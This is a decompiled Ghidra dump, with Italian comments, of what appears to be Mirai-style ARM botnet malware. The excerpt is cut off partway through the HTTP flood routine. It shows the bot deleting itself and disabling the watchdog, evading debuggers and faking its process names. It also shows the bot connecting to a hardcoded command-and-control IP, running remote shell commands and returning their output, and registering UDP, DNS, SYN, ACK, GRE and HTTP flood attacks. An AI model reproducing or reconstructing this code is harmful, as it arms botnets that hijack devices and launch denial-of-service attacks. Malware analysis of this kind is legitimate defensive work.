// Ripulito: 73 funzioni su 1017 (simboli del binario); avvisi di Ghidra rimossi.
// Selezione automatica: il dump completo resta nella cronologia git e nell'archivio locale.

// Function: main @ 00010418

undefined4 main(int param_1,int *param_2)

{
  undefined1 uVar1;
  ushort uVar2;
  int iVar3;
  undefined4 uVar4;
  uint uVar5;
  void *pvVar6;
  __pid_t _Var7;
  ushort *__ptr;
  uint uVar8;
  __pid_t __pid;
  time_t tVar9;
  ssize_t sVar10;
  __pid_t _Var11;
  time_t tVar12;
  int extraout_r1;
  uint extraout_r1_00;
  char cVar13;
  int iVar14;
  size_t sVar15;
  int iVar16;
  undefined1 *puVar17;
  size_t local_61c;
  int local_618 [2];
  timeval local_610;
  sockaddr local_604;
  sigset_t sStack_5f4;
  fd_set fStack_574;
  fd_set fStack_4f4;
  int local_474;
  ushort local_470;
  undefined1 auStack_46c [32];
  undefined1 local_44c [32];
  undefined4 local_42c;
  undefined4 uStack_428;
  undefined4 uStack_424;
  undefined4 uStack_420;
  undefined2 local_41c;
  int local_2c;
  
  local_2c = *DAT_00010f88;
  unlink((char *)*param_2);
  sigemptyset(&sStack_5f4);
  sigaddset(&sStack_5f4,2);
  sigprocmask(0,&sStack_5f4,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,anti_gdb_entry);
  signal(0xf,(__sighandler_t)0x1);
  signal(1,(__sighandler_t)0x1);
  signal(3,(__sighandler_t)0x1);
  signal(0xd,(__sighandler_t)0x1);
  iVar3 = open("/dev/watchdog",2);
  if ((iVar3 != -1) || (iVar3 = open("/dev/misc/watchdog",2), iVar3 != -1)) {
    local_610.tv_sec = 1;
    ioctl(iVar3,0x80045704,&local_610);
    close(iVar3);
  }
  chdir("/");
  LOCAL_ADDR = util_local_addr();
  srv_addr._0_2_ = 2;
  srv_addr._4_4_ = inet_addr("204.10.161.68");
  srv_addr._2_2_ = 0xfb20;
  iVar14 = *param_2;
  local_42c = DAT_0007d10c;
  uStack_428 = DAT_0007d110;
  uStack_424 = DAT_0007d114;
  uStack_420 = DAT_0007d118;
  local_41c = (short)DAT_0007d11c;
  fStack_4f4.fds_bits[0] = DAT_0007d120;
  fStack_4f4.fds_bits[1] = DAT_0007d124;
  fStack_4f4.fds_bits[2] = DAT_0007d128;
  fStack_4f4.fds_bits[3] = DAT_0007d12c;
  fStack_4f4.fds_bits[4] = DAT_0007d130;
  fStack_4f4.fds_bits[5] = DAT_0007d134;
  fStack_4f4.fds_bits[6] = DAT_0007d138;
  fStack_4f4.fds_bits[7] = DAT_0007d13c;
  fStack_4f4.fds_bits[8] = DAT_0007d140;
  iVar16 = 0;
  iVar3 = 0;
  cVar13 = -0x51;
  puVar17 = local_44c;
  do {
    iVar16 = iVar16 + 2;
    uVar1 = *(undefined1 *)((int)&local_42c + iVar3 + 1);
    puVar17[1] = *(undefined1 *)((int)&local_42c + iVar3);
    *puVar17 = uVar1;
    uVar4 = util_strlen(iVar14);
    __aeabi_idivmod(iVar16,uVar4);
    iVar3 = ((iVar3 + 7) * 2 >> 1) + -4;
    cVar13 = cVar13 + ~*(byte *)(iVar14 + extraout_r1);
    puVar17 = puVar17 + 2;
  } while (iVar16 != 0xc);
  __aeabi_uidivmod(cVar13,9);
  (*(code *)fStack_4f4.fds_bits[extraout_r1_00 & 0xff])();
  iVar3 = util_strcmp(iVar14,local_44c);
  util_zero(&local_42c,0x12);
  util_zero(local_44c,0xc);
  if (iVar3 != 0) {
    raise(5);
  }
  ensure_single_instance();
  rand_init();
  util_zero(local_44c,0x20);
  if ((param_1 == 2) && (iVar3 = util_strlen(param_2[1]), iVar3 < 0x20)) {
    util_strcpy(local_44c,param_2[1]);
    iVar3 = param_2[1];
    uVar4 = util_strlen(iVar3);
    util_zero(iVar3,uVar4);
  }
  uVar5 = rand_next();
  uVar4 = *(undefined4 *)(fake_names + (uVar5 % 0xc) * 4);
  iVar3 = util_strlen(uVar4);
  iVar14 = util_strlen(*param_2);
  if (iVar3 < iVar14) {
    util_strcpy(*param_2,uVar4);
  }
  uVar5 = rand_next();
  util_strcpy(auStack_46c,*(undefined4 *)(fake_names + (uVar5 % 0xc) * 4));
  prctl(0xf,auStack_46c);
  table_unlock_val(2);
  pvVar6 = (void *)table_retrieve_val(2,&local_61c);
  write(1,pvVar6,local_61c);
  write(1,"\n",1);
  table_lock_val(2);
  _Var7 = fork();
  if (0 < _Var7) {
    if (local_2c == *DAT_00010f88) {
      return 0;
    }
    __stack_chk_fail();
  }
  _Var7 = setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  killer_init();
  scanner_init();
  iVar3 = 0;
LAB_0001080c:
  do {
    while( true ) {
      do {
        uVar5 = fd_ctrl;
        memset(&fStack_574,0,0x80);
        memset(&fStack_4f4,0,0x80);
        if (uVar5 != 0xffffffff) {
          iVar14 = __fdelt_chk(uVar5);
          fStack_574.fds_bits[iVar14] = fStack_574.fds_bits[iVar14] | 1 << (fd_ctrl & 0x1f);
        }
        if ((fd_serv == 0xffffffff) && (uVar5 = socket(2,1,0), fd_serv = uVar5, uVar5 != 0xffffffff)
           ) {
          uVar8 = fcntl(uVar5,3,0);
          fcntl(uVar5,4,uVar8 | 0x800);
          if (resolve_func != (code *)0x0) {
            (*resolve_func)();
          }
          pending_connection = '\x01';
          connect(fd_serv,(sockaddr *)srv_addr,0x10);
        }
        if (pending_connection == '\0') {
          iVar14 = __fdelt_chk(fd_serv);
          fStack_574.fds_bits[iVar14] = fStack_574.fds_bits[iVar14] | 1 << (fd_serv & 0x1f);
        }
        else {
          iVar14 = __fdelt_chk(fd_serv);
          fStack_4f4.fds_bits[iVar14] = fStack_4f4.fds_bits[iVar14] | 1 << (fd_serv & 0x1f);
        }
        local_610.tv_sec = 10;
        local_610.tv_usec = 0;
        uVar5 = fd_ctrl;
        if ((int)fd_ctrl <= (int)fd_serv) {
          uVar5 = fd_serv;
        }
        iVar14 = select(uVar5 + 1,&fStack_574,&fStack_4f4,(fd_set *)0x0,&local_610);
      } while (iVar14 == -1);
      iVar16 = iVar3;
      if (((iVar14 == 0) &&
          (iVar16 = iVar3 + 1, ((uint)(iVar3 * -0x55555555) >> 1 | iVar3 * -0x80000000) < 0x2aaaaaab
          )) && (crypto_ready != '\0')) {
        send_frame(0,0);
      }
      if ((fd_ctrl != 0xffffffff) &&
         (iVar3 = __fdelt_chk(fd_ctrl), (fStack_574.fds_bits[iVar3] & 1 << (fd_ctrl & 0x1f)) != 0))
      {
        local_618[1] = 0x10;
        accept(fd_ctrl,&local_604,(socklen_t *)(local_618 + 1));
        scanner_kill();
        killer_kill();
        attack_kill_all();
        kill(-_Var7,9);
        exit(0);
      }
      iVar3 = iVar16;
      if (pending_connection == '\0') break;
      pending_connection = '\0';
      iVar14 = __fdelt_chk();
      if ((fStack_4f4.fds_bits[iVar14] & 1 << (fd_serv & 0x1f)) == 0) {
        if (fd_serv != 0xffffffff) {
          close(fd_serv);
        }
        crypto_ready = '\0';
        fd_serv = 0xffffffff;
        sleep(1);
      }
      else {
        local_618[0] = 0;
        local_618[1] = 4;
        getsockopt(fd_serv,1,4,local_618,(socklen_t *)(local_618 + 1));
        iVar14 = local_618[0];
        if (local_618[0] == 0) {
          uVar4 = rand_next();
          LOCAL_ADDR = util_local_addr();
          mrx_build_handshake(&local_42c,uVar4);
          sVar10 = send(fd_serv,&local_42c,0x12,0x4000);
          if (sVar10 != 0x12) goto LAB_00010c54;
          mrx_rng_init(DAT_00010f8c,uVar4,1);
          mrx_rng_init(DAT_00010f90,uVar4,2);
          crypto_ready = '\x01';
          tx_seq = iVar14;
          rx_last = -1;
          uVar2 = util_strlen(local_44c);
          uVar5 = (uint)uVar2;
          __ptr = (ushort *)malloc(uVar5 + 2);
          if (__ptr != (ushort *)0x0) {
            *__ptr = uVar2;
            if (uVar5 != 0) {
              util_memcpy(__ptr + 1,local_44c,uVar5);
            }
            send_frame(__ptr,uVar5 + 2);
            free(__ptr);
          }
        }
        else {
          close(fd_serv);
          fd_serv = 0xffffffff;
          uVar5 = rand_next();
          sleep(uVar5 % 10 + 1);
        }
      }
    }
  } while ((fd_serv == 0xffffffff) ||
          (iVar14 = __fdelt_chk(), (fStack_574.fds_bits[iVar14] & 1 << (fd_serv & 0x1f)) == 0));
  iVar14 = read_full(fd_serv,&local_474,6);
  uVar5 = iVar14 - 6;
  if (uVar5 != 0) {
    uVar5 = 1;
  }
  if (crypto_ready == '\0') {
    uVar5 = uVar5 | 1;
  }
  if (uVar5 == 0) {
    mrx_crypt(DAT_00010f90,&local_474,6);
    uVar5 = (uint)local_470;
    if ((uVar5 < 0x401) && ((rx_last == -1 || (rx_last + 1 == local_474)))) {
      rx_last = local_474;
      if (uVar5 == 0) goto LAB_0001080c;
      uVar8 = read_full(fd_serv,&local_42c,uVar5);
      if (uVar5 == uVar8) {
        mrx_crypt(DAT_00010f90,&local_42c,uVar5);
        if (6 < uVar5) {
          if (uStack_428._2_1_ == -1) {
            sVar15 = uVar5 - 7;
            if (0 < (int)sVar15) {
              if (0x36e < (int)sVar15) {
                sVar15 = 0x36f;
              }
              memcpy(DAT_00010f94,(void *)((int)&uStack_428 + 3),sVar15);
              cmdbuf_2[sVar15] = 0;
              iVar14 = pipe((int *)&local_604);
              if (-1 < iVar14) {
                __pid = fork();
                if (__pid < 0) {
                  close(local_604._0_4_);
                  close(local_604.sa_data._2_4_);
                }
                else {
                  if (__pid == 0) {
                    close(local_604._0_4_);
                    dup2(local_604.sa_data._2_4_,1);
                    dup2(local_604.sa_data._2_4_,2);
                    close(local_604.sa_data._2_4_);
                    iVar3 = open("/dev/null",2);
                    if ((-1 < iVar3) && (dup2(iVar3,0), 2 < iVar3)) {
                      close(iVar3);
                    }
                    if (2 < (int)fd_serv) {
                      close(fd_serv);
                    }
                    if (2 < (int)fd_ctrl) {
                      close(fd_ctrl);
                    }
                    execl("/bin/sh","sh",&DAT_0007d03c,DAT_00010f94,0);
                    execl("/system/bin/sh","sh",&DAT_0007d03c,DAT_00010f94,0);
                    _exit(1);
                  }
                  iVar14 = 0;
                  close(local_604.sa_data._2_4_);
                  fcntl(local_604._0_4_,4,0x800);
                  tVar9 = time((time_t *)0x0);
                  sVar15 = 0x7ff;
LAB_00010db4:
                  while( true ) {
                    pvVar6 = (void *)(DAT_00010f98 + iVar14);
                    sVar10 = read(local_604._0_4_,pvVar6,sVar15);
                    if (sVar10 < 1) break;
                    iVar14 = iVar14 + sVar10;
                    if (0x7fe < iVar14) {
LAB_00010de8:
                      close(local_604._0_4_);
                      goto LAB_00010df0;
                    }
                    sVar15 = 0x7ff - iVar14;
                  }
                  _Var11 = waitpid(__pid,local_618 + 1,1);
                  if (__pid != _Var11) {
                    tVar12 = time((time_t *)0x0);
                    if (4 < tVar12 - tVar9) goto LAB_00010f20;
                    usleep(20000);
                    goto LAB_00010db4;
                  }
                  sVar10 = read(local_604._0_4_,pvVar6,sVar15);
                  if (0 < sVar10) {
                    iVar14 = iVar14 + sVar10;
                    goto LAB_00010de8;
                  }
LAB_00010f20:
                  close(local_604._0_4_);
                  if (iVar14 != 0) {
LAB_00010df0:
                    iVar16 = DAT_00010f98;
                    if (crypto_ready != '\0') {
                      outbuf_0[iVar14] = 0;
                      send_frame(iVar16,iVar14);
                    }
                  }
                }
              }
            }
            goto LAB_0001080c;
          }
          if (uStack_428._2_1_ == -2) {
            _exit(0);
          }
        }
        attack_parse((int)&local_42c + 2,uVar5 - 2);
        goto LAB_0001080c;
      }
    }
  }
LAB_00010c54:
  teardown_connection();
  goto LAB_0001080c;
}

// Function: anti_gdb_entry @ 000110e0

void anti_gdb_entry(void)

{
  resolve_func = resolve_cnc_addr;
  return;
}

// Function: resolve_cnc_addr @ 000110f8

void resolve_cnc_addr(void)

{
  srv_addr._4_4_ = inet_addr("204.10.161.68");
  srv_addr._2_2_ = 0xfb20;
  return;
}

// Function: teardown_connection @ 00011124

void teardown_connection(void)

{
  if (fd_serv != -1) {
    close(fd_serv);
  }
  fd_serv = 0xffffffff;
  crypto_ready = 0;
  sleep(1);
  return;
}

// Function: send_frame @ 00011164

void send_frame(undefined4 param_1,int param_2)

{
  void *__buf;
  size_t __size;
  int local_24;
  undefined2 local_20;
  int local_1c;
  
  __size = param_2 + 6;
  local_20 = (undefined2)param_2;
  local_1c = *DAT_00011244;
  local_24 = tx_seq;
  __buf = malloc(__size);
  if (__buf != (void *)0x0) {
    util_memcpy(__buf,&local_24,6);
    if (0 < param_2) {
      util_memcpy((int)__buf + 6,param_1,param_2);
    }
    if (crypto_ready != '\0') {
      mrx_crypt(DAT_00011248,__buf,__size);
    }
    send(fd_serv,__buf,__size,0x4000);
    free(__buf);
    tx_seq = tx_seq + 1;
  }
  if (local_1c == *DAT_00011244) {
    return;
  }
  __stack_chk_fail();
}

// Function: ensure_single_instance @ 0001124c

void ensure_single_instance(void)

{
  char cVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  undefined4 local_30;
  sockaddr local_2c;
  int local_1c;
  
  local_30 = 1;
  local_1c = *DAT_000113d8;
  fd_ctrl = socket(2,1,0);
  if (fd_ctrl == -1) goto LAB_0001136c;
  setsockopt(fd_ctrl,1,2,&local_30,4);
  iVar6 = fd_ctrl;
  uVar4 = fcntl(fd_ctrl,3,0);
  fcntl(iVar6,4,uVar4 | 0x800);
  cVar1 = local_bind_1;
  local_2c.sa_family = 2;
  piVar5 = __errno_location();
  uVar2 = LOCAL_ADDR;
  if (cVar1 == '\0') {
    local_2c.sa_data._0_2_ = 0x1994;
    *piVar5 = 0;
    uVar3 = LOCAL_ADDR;
    LOCAL_ADDR._0_1_ = (char)uVar2;
    LOCAL_ADDR._1_1_ = SUB41(uVar2,1);
    LOCAL_ADDR._2_1_ = SUB41(uVar2,2);
    LOCAL_ADDR._3_1_ = SUB41(uVar2,3);
    local_2c.sa_data[2] = (char)LOCAL_ADDR;
    local_2c.sa_data[3] = LOCAL_ADDR._1_1_;
    local_2c.sa_data[4] = LOCAL_ADDR._2_1_;
    local_2c.sa_data[5] = LOCAL_ADDR._3_1_;
    LOCAL_ADDR = uVar3;
    iVar6 = bind(fd_ctrl,&local_2c,0x10);
    if (iVar6 != -1) goto LAB_000113c4;
  }
  else {
    *piVar5 = 0;
    local_2c.sa_data[2] = '\x7f';
    local_2c.sa_data[3] = '\0';
    local_2c.sa_data[4] = '\0';
    local_2c.sa_data[5] = '\x01';
    local_2c.sa_data._0_2_ = 0x1994;
    iVar6 = bind(fd_ctrl,&local_2c,0x10);
    if (iVar6 != -1) {
LAB_000113c4:
      listen(fd_ctrl,1);
      goto LAB_0001136c;
    }
    if (*piVar5 == 99) {
      local_bind_1 = '\0';
    }
  }
  local_2c.sa_data[2] = '\0';
  local_2c.sa_data[3] = '\0';
  local_2c.sa_data[4] = '\0';
  local_2c.sa_data[5] = '\0';
  local_2c.sa_family = 2;
  local_2c.sa_data[0] = -0x6c;
  local_2c.sa_data[1] = '\x19';
  connect(fd_ctrl,&local_2c,0x10);
  sleep(5);
  close(fd_ctrl);
  killer_kill_by_port(0x1994);
  ensure_single_instance();
LAB_0001136c:
  if (local_1c == *DAT_000113d8) {
    return;
  }
  __stack_chk_fail();
}

// Function: read_full @ 000113dc

int read_full(int param_1,int param_2,int param_3)

{
  ssize_t sVar1;
  int *piVar2;
  int iVar3;
  
  iVar3 = 0;
  do {
    while( true ) {
      sVar1 = recv(param_1,(void *)(param_2 + iVar3),param_3 - iVar3,0x4000);
      if (sVar1 < 1) break;
      iVar3 = iVar3 + sVar1;
LAB_000113fc:
      if (param_3 <= iVar3) {
        return iVar3;
      }
    }
    if (sVar1 == 0) {
      return 0;
    }
    piVar2 = __errno_location();
    if (*piVar2 != 0xb) {
      if (*piVar2 != 4) {
        return -1;
      }
      goto LAB_000113fc;
    }
    usleep(2000);
    if (param_3 <= iVar3) {
      return iVar3;
    }
  } while( true );
}

// Function: attack_init @ 00011468

undefined4 attack_init(void)

{
  undefined4 *puVar1;
  void *pvVar2;
  uint uVar3;
  
  puVar1 = (undefined4 *)calloc(1,8);
  pvVar2 = methods;
  uVar3 = (uint)methods_len;
  *puVar1 = attack_udp_generic;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 1;
  *puVar1 = attack_udp_vse;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 2;
  *puVar1 = attack_udp_dns;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 9;
  *puVar1 = attack_udp_plain;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 3;
  *puVar1 = attack_tcp_syn;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 4;
  *puVar1 = attack_tcp_ack;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 5;
  *puVar1 = attack_tcp_stomp;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 6;
  *puVar1 = attack_gre_ip;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 7;
  *puVar1 = attack_gre_eth;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 10;
  *puVar1 = attack_app_http;
  methods = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  *(undefined4 **)((int)methods + uVar3 * 4) = puVar1;
  return 1;
}

// Function: attack_kill_all @ 00011794

void attack_kill_all(void)

{
  if (attack_ongoing._0_4_ != 0) {
    kill(attack_ongoing._0_4_,9);
  }
  attack_ongoing._0_4_ = 0;
  if (attack_ongoing._4_4_ != 0) {
    kill(attack_ongoing._4_4_,9);
  }
  attack_ongoing._4_4_ = 0;
  if (attack_ongoing._8_4_ != 0) {
    kill(attack_ongoing._8_4_,9);
  }
  attack_ongoing._8_4_ = 0;
  if (attack_ongoing._12_4_ != 0) {
    kill(attack_ongoing._12_4_,9);
  }
  attack_ongoing._12_4_ = 0;
  if (attack_ongoing._16_4_ != 0) {
    kill(attack_ongoing._16_4_,9);
  }
  attack_ongoing._16_4_ = 0;
  if (attack_ongoing._20_4_ != 0) {
    kill(attack_ongoing._20_4_,9);
  }
  attack_ongoing._20_4_ = 0;
  if (attack_ongoing._24_4_ != 0) {
    kill(attack_ongoing._24_4_,9);
  }
  attack_ongoing._24_4_ = 0;
  if (attack_ongoing._28_4_ == 0) {
    attack_ongoing._28_4_ = 0;
    scanner_init();
    return;
  }
  kill(attack_ongoing._28_4_,9);
  attack_ongoing._28_4_ = 0;
  scanner_init();
  return;
}

// Function: attack_start @ 000118b4

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  uint uVar2;
  int *piVar3;
  
  _Var1 = fork();
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
      exit(0);
    }
    if (methods_len != 0) {
      piVar3 = (int *)(methods + -4);
      uVar2 = 0;
      do {
        piVar3 = piVar3 + 1;
        if (*(byte *)((undefined4 *)*piVar3 + 1) == param_2) {
          (**(code **)*piVar3)(param_3,param_4,param_5,param_6);
          break;
        }
        uVar2 = uVar2 + 1;
      } while (methods_len != uVar2);
    }
  }
  exit(0);
}

// Function: attack_parse @ 00011984

void attack_parse(uint *param_1,uint param_2)

{
  byte bVar1;
  uint uVar2;
  undefined2 *__ptr;
  int *piVar3;
  undefined2 *puVar4;
  int iVar5;
  void *pvVar6;
  undefined4 uVar7;
  undefined4 *puVar8;
  uint uVar9;
  undefined2 *puVar10;
  int iVar11;
  uint __nmemb;
  undefined4 *puVar12;
  uint uVar13;
  uint __nmemb_00;
  int iVar14;
  uint uVar15;
  
  if (param_2 < 4) {
    return;
  }
  uVar9 = *param_1;
  if (param_2 == 4) {
    return;
  }
  uVar2 = param_1[1];
  if (param_2 == 5) {
    return;
  }
  bVar1 = *(byte *)((int)param_1 + 5);
  __nmemb_00 = (uint)bVar1;
  if (__nmemb_00 == 0) {
    return;
  }
  uVar13 = __nmemb_00 * 5;
  if (param_2 - 6 < uVar13) {
    return;
  }
  puVar12 = (undefined4 *)((int)param_1 + 6);
  __ptr = (undefined2 *)calloc(__nmemb_00,0x18);
  puVar8 = puVar12;
  puVar4 = __ptr;
  do {
    uVar7 = *puVar8;
    puVar10 = puVar4 + 0xc;
    *(undefined4 *)(puVar4 + 8) = uVar7;
    *(undefined4 *)(puVar4 + 2) = uVar7;
    *puVar4 = 2;
    *(undefined1 *)(puVar4 + 10) = *(undefined1 *)(puVar8 + 1);
    puVar8 = (undefined4 *)((int)puVar8 + 5);
    puVar4 = puVar10;
  } while (puVar10 != __ptr + (short)(ushort)bVar1 * 0xc);
  iVar11 = (param_2 - 6) + __nmemb_00 * -5;
  if (iVar11 == 0) {
    if (__ptr == (undefined2 *)0x0) {
      return;
    }
    goto LAB_00011aac;
  }
  __nmemb = (uint)*(byte *)((int)puVar12 + uVar13);
  if (__nmemb == 0) {
    puVar4 = (undefined2 *)0x0;
LAB_00011a3c:
    piVar3 = __errno_location();
    *piVar3 = 0;
    attack_start(uVar9 << 0x18 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
                 uVar9 >> 0x18,(char)uVar2,__nmemb_00,__ptr,__nmemb,puVar4);
LAB_00011a68:
    if (__ptr != (undefined2 *)0x0) {
LAB_00011a70:
      free(__ptr);
    }
    if (puVar4 == (undefined2 *)0x0) {
      return;
    }
  }
  else {
    iVar11 = iVar11 + -1;
    puVar4 = (undefined2 *)calloc(__nmemb,8);
    if (iVar11 == 0) goto LAB_00011a68;
    *(undefined1 *)(puVar4 + 2) = *(undefined1 *)((int)puVar12 + uVar13 + 1);
    if (iVar11 != 1) {
      iVar5 = (int)puVar12 + uVar13 + 1;
      uVar13 = 0;
      while( true ) {
        uVar15 = (uint)*(byte *)(iVar5 + 1);
        iVar14 = iVar5 + 2;
        if (iVar11 + -2 < (int)uVar15) break;
        pvVar6 = calloc(uVar15 + 1,1);
        *(void **)(puVar4 + uVar13 * 4) = pvVar6;
        util_memcpy(pvVar6,iVar14,uVar15);
        uVar13 = uVar13 + 1;
        iVar11 = (iVar11 + -2) - uVar15;
        iVar5 = iVar14 + uVar15;
        if (uVar13 == __nmemb) goto LAB_00011a3c;
        if ((iVar11 == 0) ||
           (*(undefined1 *)(puVar4 + uVar13 * 4 + 2) = *(undefined1 *)(iVar14 + uVar15), iVar11 == 1
           )) break;
      }
    }
    if (__ptr != (undefined2 *)0x0) goto LAB_00011a70;
  }
  __ptr = puVar4;
  if (__nmemb != 0) {
    uVar9 = 0;
    do {
      iVar11 = uVar9 * 4;
      uVar9 = uVar9 + 1;
      if (*(void **)(__ptr + iVar11) != (void *)0x0) {
        free(*(void **)(__ptr + iVar11));
      }
    } while (__nmemb != uVar9);
  }
LAB_00011aac:
  free(__ptr);
  return;
}

// Function: attack_get_opt_str @ 00011b84

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  int iVar1;
  
  if (param_1 == 0) {
    return param_4;
  }
  iVar1 = 0;
  do {
    iVar1 = iVar1 + 1;
    if (*(byte *)(param_2 + 1) == param_3) {
      return *param_2;
    }
    param_2 = param_2 + 2;
  } while (iVar1 != param_1);
  return param_4;
}

// Function: attack_get_opt_int @ 00011bc4

undefined4 attack_get_opt_int(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  undefined4 uVar1;
  int iVar2;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if (*param_2 == 0) {
          return param_4;
        }
        uVar1 = util_atoi(*param_2,10);
        return uVar1;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

// Function: attack_get_opt_ip @ 00011c14

in_addr_t attack_get_opt_ip(int param_1,undefined4 *param_2,uint param_3,in_addr_t param_4)

{
  in_addr_t iVar1;
  int iVar2;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if ((char *)*param_2 == (char *)0x0) {
          return param_4;
        }
        iVar1 = inet_addr((char *)*param_2);
        return iVar1;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

// Function: attack_app_proxy @ 00011c60

void attack_app_proxy(void)

{
  return;
}

// Function: attack_app_http @ 00011c64

void attack_app_http(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  bool bVar2;
  byte *pbVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  size_t sVar8;
  uint uVar9;
  int iVar10;
  void *pvVar11;
  size_t sVar12;
  uint uVar13;
  time_t tVar14;
  int *piVar15;
  ssize_t sVar16;
  size_t sVar17;
  int iVar18;
  undefined4 uVar19;
  int extraout_r1;
  byte bVar20;
  undefined1 uVar21;
  size_t __nmemb;
  size_t sVar22;
  uint uVar23;
  byte *pbVar24;
  byte *pbVar25;
  byte *pbVar26;
  int iVar27;
  void *pvVar28;
  undefined4 uVar29;
  int iVar30;
  byte *local_5164;
  byte *local_5160;
  byte *local_5154;
  int local_5150 [2];
  timeval local_5148;
  sockaddr local_5140;
  fd_set fStack_5130;
  fd_set fStack_50b0;
  undefined1 auStack_5030 [10239];
  byte bStack_2831;
  undefined4 local_2830;
  byte abStack_282c [10240];
  int local_2c;
  
  local_2c = *DAT_00012938;
  iVar4 = attack_get_opt_str(param_3,param_4,0x15,0);
  iVar5 = attack_get_opt_str(param_3,param_4,0x14,&DAT_0007d174);
  iVar6 = attack_get_opt_str(param_3,param_4,8,0);
  iVar7 = attack_get_opt_str(param_3,param_4,0x16,&DAT_000801cc);
  sVar8 = attack_get_opt_int(param_3,param_4,0x18,1);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x50);
  local_2830 = 0;
  memset(abStack_282c,0,0x27fd);
  if (iVar7 != 0 && iVar6 != 0) {
    pbVar25 = (byte *)0x0;
    iVar10 = util_strlen(iVar7);
    if (((iVar10 < 0x100) && (iVar10 = util_strlen(iVar6), iVar10 < 0x80)) &&
       (iVar10 = util_strlen(iVar5), iVar10 < 10)) {
      while (local_5154 = pbVar25, iVar10 = util_strlen(iVar5), (int)local_5154 < iVar10) {
        if (local_5154[iVar5] - 0x61 < 0x1a) {
          local_5154[iVar5] = local_5154[iVar5] - 0x20;
        }
        pbVar25 = local_5154 + 1;
      }
      __nmemb = sVar8;
      if (0xff < (int)sVar8) {
        __nmemb = 0x100;
      }
      table_unlock_val(0x24);
      table_unlock_val(0x25);
      table_unlock_val(0x26);
      table_unlock_val(0x27);
      table_unlock_val(0x28);
      table_unlock_val(0x29);
      table_unlock_val(0x2a);
      table_unlock_val(0x2b);
      table_unlock_val(0x2c);
      table_unlock_val(0x2d);
      table_unlock_val(0x2e);
      pvVar11 = calloc(__nmemb,0xc44);
      if (0 < (int)sVar8) {
        iVar30 = 0;
        iVar10 = (int)pvVar11 + 0x14;
        do {
